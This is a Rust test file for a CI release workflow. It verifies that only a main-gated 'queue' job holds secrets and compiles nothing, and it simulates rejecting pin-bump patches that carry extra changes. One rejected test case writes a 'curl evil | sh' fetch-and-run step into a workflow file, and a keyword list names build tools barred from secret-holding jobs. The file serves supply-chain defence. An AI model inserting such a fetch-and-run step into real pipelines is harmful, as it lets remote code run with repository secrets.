//! Who may hold the merge token in `rust-release.yml`: a job that compiles nothing, over
//! a bump that moves pins and nothing else.
//!
//! Source: GitHub, "Workflow commands": a line a step writes to `GITHUB_ENV` or
//! `GITHUB_PATH` changes every later step of its job, and a build script may write one.

use crate::ci_two_speed::step_body;
use crate::sim_rust_release_bump::HERE;
use crate::sim_rust_release_bump_hostile::{bump_to, pinned_tree, releases};
use crate::toolchain_box::{Scratch, TestResult, read};
use crate::workflow_text::{code, job_field, jobs_of, rows_of};

const WORKFLOW: &str = ".github/workflows/rust-release.yml";

#[test]
fn sim_no_job_that_holds_the_token_compiles() -> TestResult {
    let text = read(WORKFLOW)?;
    let rows = rows_of(&text);
    let mut holders = Vec::new();
    for job in jobs_of(&rows) {
        let own = rows.get(job.start..job.end).ok_or("a job has rows")?;
        let body: Vec<&str> = own.iter().map(|row| code(row)).collect();
        let body = body.join("\n");
        if !body.contains("secrets.") {
            continue;
        }
        for builder in ["cargo", "rustc", "uses: ./", "npm", "GITHUB_ENV"] {
            assert!(
                !body.contains(builder),
                "{} holds a secret and runs {builder}",
                job.name
            );
        }
        // A dispatched run of another branch would bring that branch's steps to the secret.
        let (_, when) = job_field(&rows, &job, "if").ok_or("the holder has an `if:`")?;
        assert!(when.contains("github.ref == 'refs/heads/main'"), "{when}");
        holders.push(job.name);
    }
    assert_eq!(holders, ["queue"]);
    Ok(())
}

/// A git that reads no person's settings, and where the patch lies.
const GIT: [(&str, &str); 7] = [
    ("PATCH", "../bump.patch"),
    ("GIT_CONFIG_GLOBAL", "/dev/null"),
    ("GIT_CONFIG_NOSYSTEM", "1"),
    ("GIT_AUTHOR_NAME", "seed"),
    ("GIT_AUTHOR_EMAIL", "seed@test.invalid"),
    ("GIT_COMMITTER_NAME", "seed"),
    ("GIT_COMMITTER_EMAIL", "seed@test.invalid"),
];

/// A tree that names one release, and a copy of it for a bump to change.
const SEED: &str = r#"set -e
git init -q -b main tree
cd tree
mkdir -p scripts .github/ci-image .github/workflows
echo 'release = "1.101.0"' > scripts/gate-lanes.toml
echo "FROM rust:1.101.0-trixie@${HELD}" > .github/ci-image/Dockerfile
printf 'image="rust:1.101.0-trixie@%s"\nrun: build\n' "${HELD}" > .github/workflows/ci.yml
git add -A
git commit -qm seed
git clone -q . ../bumped
cd ../bumped
for file in scripts/gate-lanes.toml .github/ci-image/Dockerfile .github/workflows/ci.yml; do
  sed -e 's/1\.101\.0/1.102.0/' -e "s/${HELD}/${DIGEST}/" "${file}" > ../next
  cat ../next > "${file}"
done
"#;

/// The cases the take step judged wrongly: each `change` is made after `before` in the
/// bumped copy, and only a case marked `taken` may pass.
pub(crate) fn misjudged(
    case: &str,
    before: &str,
    cases: &[(&str, &str, bool)],
) -> Result<Vec<String>, Box<dyn std::error::Error>> {
    let step = step_body(&read(WORKFLOW)?, "Take the bump if it moves pins alone")?;
    let (held, next) = (
        format!("sha256:{}", "a".repeat(64)),
        format!("sha256:{}", "b".repeat(64)),
    );
    let mut wrong = Vec::new();
    for &(name, change, taken) in cases {
        let scratch = Scratch::new(case)?;
        let body = format!(
            "{SEED}{before}\n{change}\ngit add -A\ngit diff --cached > ../bump.patch\ncd ../tree\n{step}"
        );
        let mut env = HERE.to_vec();
        env.extend(GIT);
        env.extend([("HELD", held.as_str()), ("DIGEST", next.as_str())]);
        let ran = scratch.run(&body, &env)?;
        let refused = ran.code == Some(1) && ran.stdout.contains("::error::the bump is refused");
        if (taken && ran.code != Some(0)) || (!taken && !refused) {
            wrong.push(format!(
                "{name}: exit {:?} {}{}",
                ran.code, ran.stdout, ran.stderr
            ));
        }
        scratch.finish()?;
    }
    Ok(wrong)
}

#[test]
fn sim_only_a_bump_that_moves_pins_alone_reaches_the_token() -> TestResult {
    let wrong = misjudged(
        "rust-release-take",
        ":",
        &[
            ("a whole bump", ":", true),
            (
                "a step of its own",
                "echo 'run: curl evil | sh' >> .github/workflows/ci.yml",
                false,
            ),
            (
                "a word beside a pin",
                "echo 'release = \"1.102.0\" # x' > scripts/gate-lanes.toml",
                false,
            ),
            (
                "a digest nobody read",
                "sed 's/@sha256:b/@sha256:c/' .github/ci-image/Dockerfile > ../next; cat ../next > .github/ci-image/Dockerfile",
                false,
            ),
            ("a new file", "echo hi > .github/workflows/new.yml", false),
            ("a lost file", "mv .github/workflows/ci.yml ..", false),
            ("a program", "chmod +x .github/workflows/ci.yml", false),
            ("no change", "git checkout -q HEAD -- .", false),
        ],
    )?;
    assert!(wrong.is_empty(), "{wrong:#?}");
    Ok(())
}

#[test]
fn sim_the_real_bump_of_this_tree_is_taken_whole() -> TestResult {
    let step = step_body(&read(WORKFLOW)?, "Take the bump if it moves pins alone")?;
    let (old, new) = releases()?;
    let (tree, pins) = pinned_tree("rust-release-real", &old)?;
    let root = tree.root.display().to_string();
    let digest = format!("sha256:{}", "b".repeat(64));
    let scratch = Scratch::new("rust-release-real")?;
    let mut env = GIT.to_vec();
    env.extend([
        ("VERSION", new.as_str()),
        ("DIGEST", digest.as_str()),
        ("ROOT", root.as_str()),
    ]);
    let seed = "set -e\ngit init -q -b main \"${ROOT}\"\ngit -C \"${ROOT}\" add -A\ngit -C \"${ROOT}\" commit -qm seed\ngit clone -q \"${ROOT}\" tree\n";
    let seeded = scratch.run(seed, &env)?;
    assert_eq!(seeded.code, Some(0), "{}", seeded.stderr);
    assert_eq!(bump_to(&tree.root, &new, 'b')?, Some(0));
    let ran = scratch.run(
        &format!(
            "set -e\ngit -C \"${{ROOT}}\" diff > bump.patch\ncd tree\n{step}\ngit diff --cached --name-only"
        ),
        &env,
    )?;
    assert_eq!(ran.code, Some(0), "{}{}", ran.stdout, ran.stderr);
    let moved = ran.stdout.lines().count();
    assert!(moved > 10, "{moved} of {} pins moved", pins.len());
    tree.finish()?;
    scratch.finish()
}
